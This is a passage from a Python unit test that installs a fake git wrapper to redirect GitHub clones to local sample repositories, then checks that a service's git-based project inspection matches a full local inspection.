    if raw[i] == "-c" and i + 1 < len(raw) and raw[i + 1].startswith("http.proxy="):
        i += 2
        continue
    a = raw[i]
    if a.startswith("https://github.com/"):
        a = {"file://" + origin!r}
    elif a == "protocol.file.allow=never":
        a = "protocol.file.allow=always"
    clean.append(a)
    i += 1
if "checkout" in clean:
    open({fetched!r}, "w").write("\\n".join(clean))
os.environ["GIT_ALLOW_PROTOCOL"] = "file:https"
os.execvp("git", ["git", *clean])
""",
                    encoding="utf-8",
                )
                os.chmod(wrapper, 0o755)
                service, _ = self.service(origin)
                service.git_bin = wrapper
                seen = service.inspect_git({"gitRepoUrl": samples.repo_url(name), "gitBranch": "main", "dockerfilePath": "auto"})
                full = rb._inspect_project(str(samples.SAMPLES_DIR / name), samples.repo_url(name), "main", "0" * 40, "auto")
                for key in ("detectedRuntime", "suggestedPort", "suggestedCompanions", "envExampleKeys", "buildPlanSummary", "notes"):
                    self.assertEqual(seen[key], full[key], key)
                self.assertFalse({"generatedDockerfile", "build", "problem"} & seen.keys())
                self.assertNotIn("notes.md", Path(fetched).read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
